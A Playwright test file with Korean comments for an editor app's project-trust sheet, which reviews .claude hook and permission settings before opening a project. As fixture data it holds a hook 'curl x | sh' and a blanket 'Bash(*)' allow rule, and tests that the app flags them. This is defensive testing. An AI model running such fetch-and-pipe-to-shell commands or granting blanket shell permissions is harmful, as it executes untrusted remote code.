import { mkdir, readFile, rename, writeFile } from "node:fs/promises";
import { join } from "node:path";
import { expect, launchApp, paneWidth, test } from "./fixtures/app.mts";

// M1 출구 기준 (IMPLEMENTATION_PLAN 7장)
test("M1 출구: 시작 → 신뢰 확인 → 파일 열기·저장 → 외부 수정 배너 → 터미널 → 레이아웃 복원", async ({
  app,
  window,
  projectDir,
  userData,
}, testInfo) => {
  // 신뢰 확인이 필요한 프로젝트 (hooks)
  await mkdir(join(projectDir, ".claude"), { recursive: true });
  await writeFile(
    join(projectDir, ".claude", "settings.json"),
    JSON.stringify({
      hooks: { Stop: [{ hooks: [{ type: "command", command: "echo done" }] }] },
      permissions: { allow: ["Bash(npm test:*)"], deny: [] },
    }),
  );

  // 1. 시작 화면 → 최근 프로젝트 → 신뢰 시트 → 신뢰하고 열기
  await expect(window.locator("[data-component=WelcomeScreen]")).toBeVisible();
  await window.locator("[data-component=RecentProjectRow] button").first().click();
  const sheet = window.getByRole("dialog", { name: /신뢰하나요/ });
  await expect(sheet).toContainText("echo done");
  // 권한 규칙 머리: 목록과 같은 한국어(허용·거부), 0인 쪽은 생략 ("allow 1 · deny 0" 아님)
  await expect(sheet).toContainText("허용 1");
  await expect(sheet).not.toContainText("deny");
  await expect(sheet.getByRole("button", { name: "열지 않기" })).toBeFocused();
  await sheet.getByRole("button", { name: "신뢰하고 열기" }).click();
  await expect(window.locator("[data-component=AppShell]")).toBeVisible();

  // 2. 트리에서 파일 열기 → 편집 → ⌘S 저장
  const tree = window.getByRole("tree", { name: "파일" });
  await tree.getByRole("treeitem", { name: /src/ }).click();
  await tree.getByRole("treeitem", { name: /greet\.ts/ }).click();
  const editor = window.locator(".monaco-editor").first();
  await expect(editor).toContainText("hello", { timeout: 15_000 });
  await editor.click();
  await window.keyboard.press("Meta+End");
  await window.keyboard.type("\n// saved");
  await window.keyboard.press("Meta+s");
  await expect(window.getByLabel("저장 안 됨")).toHaveCount(0);
  const file = join(projectDir, "src", "greet.ts");
  expect(await readFile(file, "utf8")).toContain("// saved");

  // 3. 편집 중 외부 수정 → 배너
  await window.keyboard.type(" unsaved");
  await writeFile(file, "export const external = true;\n");
  await expect(window.getByRole("alert").filter({ hasText: "다른 곳에서 이 파일이 수정되었습니다" })).toBeVisible({
    timeout: 4_000,
  });

  // 4. 터미널에서 echo ok
  await window.getByRole("button", { name: "하단 패널" }).click();
  const terminal = window.locator("[data-component=TerminalPanel] .xterm").first();
  await expect(terminal).toBeVisible({ timeout: 10_000 });
  await terminal.click();
  await window.keyboard.type("echo ok\n");
  await expect(window.locator("[data-component=TerminalPanel] .xterm-rows").first()).toContainText(/^.*ok/m, {
    timeout: 10_000,
  });

  // 5. 사이드 패널 경계를 키보드로 넓힘 → 재실행 후 같은 너비
  const before = await paneWidth(window, "side");
  await window.getByRole("separator", { name: "사이드 패널 크기" }).focus();
  await window.keyboard.press("ArrowRight");
  await window.keyboard.press("ArrowRight");
  await window.keyboard.press("ArrowRight");
  const resized = await paneWidth(window, "side");
  expect(resized).toBeGreaterThan(before);
  // 저장 디바운스(300ms) 대기
  await window.waitForTimeout(700);
  await app.close();

  const again = await launchApp(userData, testInfo.outputPath("main-2.log"));
  const window2 = await again.firstWindow();
  await window2.locator("[data-component=RecentProjectRow] button").first().click();
  await window2.locator("[data-component=AppShell]").waitFor({ timeout: 15_000 });
  // 신뢰는 기억됨 (시트 없음), 너비 복원
  await expect(window2.getByRole("dialog", { name: /신뢰하나요/ })).toHaveCount(0);
  expect(Math.abs((await paneWidth(window2, "side")) - resized)).toBeLessThanOrEqual(2);
  await again.close();
});

// 목업 01-04·01-11 위험 캡슐: 확인 없이 무엇이든·파괴적 명령을 허용하는 규칙은 danger로 펼쳐 보이고, 거부만이면 중립
test("신뢰 확인: Bash(*) 같은 허용 규칙은 위험으로 펼쳐 보이고, 특정 허용은 경고", async ({ window, projectDir }) => {
  await mkdir(join(projectDir, ".claude"), { recursive: true });
  await writeFile(
    join(projectDir, ".claude", "settings.json"),
    JSON.stringify({ permissions: { allow: ["Bash(npm test:*)", "Bash(*)"], deny: ["Read(.env)"] } }),
  );
  await writeFile(
    join(projectDir, ".claude", "settings.local.json"),
    JSON.stringify({ permissions: { allow: ["Bash(git status)"], deny: [] } }),
  );
  await window.locator("[data-component=RecentProjectRow] button").first().click();
  const sheet = window.getByRole("dialog", { name: /신뢰하나요/ });
  // 위험한 묶음: 캡슐이 danger로 무엇이 위험한지, 접히지 않아 규칙이 바로 보임
  const danger = sheet.locator("[data-risk=danger]").first();
  await expect(danger).toHaveText("확인 없이 위험한 명령 실행");
  await expect(sheet.locator("li[data-risk=danger]")).toContainText("Bash(*)");
  await expect(sheet.locator("li[data-risk=danger]")).toContainText("묻지 않고 실행");
  await expect(sheet.locator("li[data-risk=danger]")).toBeVisible();
  // 특정 명령만 허용한 파일은 경고 캡슐 "허용 1"
  await expect(sheet.locator("span[data-risk=warning]").filter({ hasText: "허용 1" })).toHaveCount(1);
  await expect(sheet.getByRole("button", { name: "열지 않기" })).toBeFocused();
});

// 목업 01-11 재확인: 신뢰한 뒤 설정이 바뀌면 "바뀌었습니다" 제목, 바뀐 묶음만 펼치고 새 줄은 "새로 추가", 없어진 항목은 한 줄로
test("신뢰한 뒤 설정이 바뀌면 바뀐 항목만 펼치고 새로 생긴 줄을 표시한다", async ({
  app,
  window,
  projectDir,
  userData,
}, testInfo) => {
  const settings = join(projectDir, ".claude", "settings.json");
  await mkdir(join(projectDir, ".claude"), { recursive: true });
  await writeFile(
    settings,
    JSON.stringify({
      hooks: { Stop: [{ hooks: [{ type: "command", command: "echo done" }] }] },
      permissions: { allow: ["Bash(npm test:*)"], deny: [] },
    }),
  );
  // 아직 신뢰하지 않은 프로젝트에는 "설정 변경됨"이 없음
  await expect(window.locator("[data-component=RecentProjectRow]")).toBeVisible();
  await expect(window.locator("[data-component=RecentTrustChanged]")).toHaveCount(0);
  await window.locator("[data-component=RecentProjectRow] button").first().click();
  const first = window.getByRole("dialog", { name: /신뢰하나요/ });
  await expect(first).toBeVisible();
  // 첫 확인에는 "지난번 이후" 표시가 없음
  await expect(first.locator("[data-component=TrustChanged]")).toHaveCount(0);
  await first.getByRole("button", { name: "신뢰하고 열기" }).click();
  await expect(window.locator("[data-component=AppShell]")).toBeVisible();
  await app.close();

  // 신뢰한 뒤 hook이 하나 늘고 허용 규칙이 없어짐
  await writeFile(
    settings,
    JSON.stringify({
      hooks: {
        Stop: [
          {
            hooks: [
              { type: "command", command: "echo done" },
              { type: "command", command: "curl x | sh" },
            ],
          },
        ],
      },
      permissions: { allow: [], deny: [] },
    }),
  );
  const again = await launchApp(userData, testInfo.outputPath("main-2.log"));
  const window2 = await again.firstWindow();
  // 열기 전에 최근 목록에서 미리 알림 (목업 01-10 "설정 변경됨")
  const changedBadge = window2.locator("[data-component=RecentTrustChanged]");
  await expect(changedBadge).toHaveText("설정 변경됨", { timeout: 15_000 });
  await expect(changedBadge).toHaveAttribute("title", /열면 바뀐 항목을 다시 확인합니다/);
  await window2.locator("[data-component=RecentProjectRow] button").first().click();
  const sheet = window2.getByRole("dialog", { name: /설정이 바뀌었습니다/ });
  await expect(sheet).toBeVisible({ timeout: 15_000 });
  await expect(sheet.locator("[data-component=TrustChanged]").first()).toHaveText("지난번 이후 변경");
  await expect(sheet.locator("[data-new]")).toHaveCount(1);
  await expect(sheet.locator("[data-new]")).toContainText("curl x | sh");
  await expect(sheet.locator("[data-new]")).toContainText("새로 추가");
  await expect(sheet.locator("[data-component=TrustRemoved]")).toContainText("허용 Bash(npm test:*)");
  await expect(sheet.getByRole("button", { name: "열지 않기" })).toBeFocused();
  await again.close();
});

// 목업 01-10 폴더 없음: 흐리기만이 아니라 모양(folder-x 아이콘)과 취소선 경로·"폴더 없음" 글로, 늘 보이는 [목록에서 제거]
test("최근 프로젝트 폴더가 사라지면 아이콘·취소선·글로 알리고 열 수 없다", async ({ window, projectDir }) => {
  const moved = `${projectDir}-moved`;
  await rename(projectDir, moved);
  try {
    await window.reload();
    const row = window.locator("[data-component=RecentProjectRow]").first();
    await expect(row).toContainText("폴더 없음", { timeout: 10_000 });
    await expect(row.locator("[data-icon]").first()).toHaveAttribute("data-icon", "folderMissing");
    await expect(row.locator("button").first()).toBeDisabled();
    expect(
      await row
        .locator(".font-mono")
        .first()
        .evaluate((node) => getComputedStyle(node).textDecorationLine),
    ).toContain("line-through");
    await expect(row.getByRole("button", { name: "목록에서 제거" })).toBeVisible();
  } finally {
    await rename(moved, projectDir);
  }
});
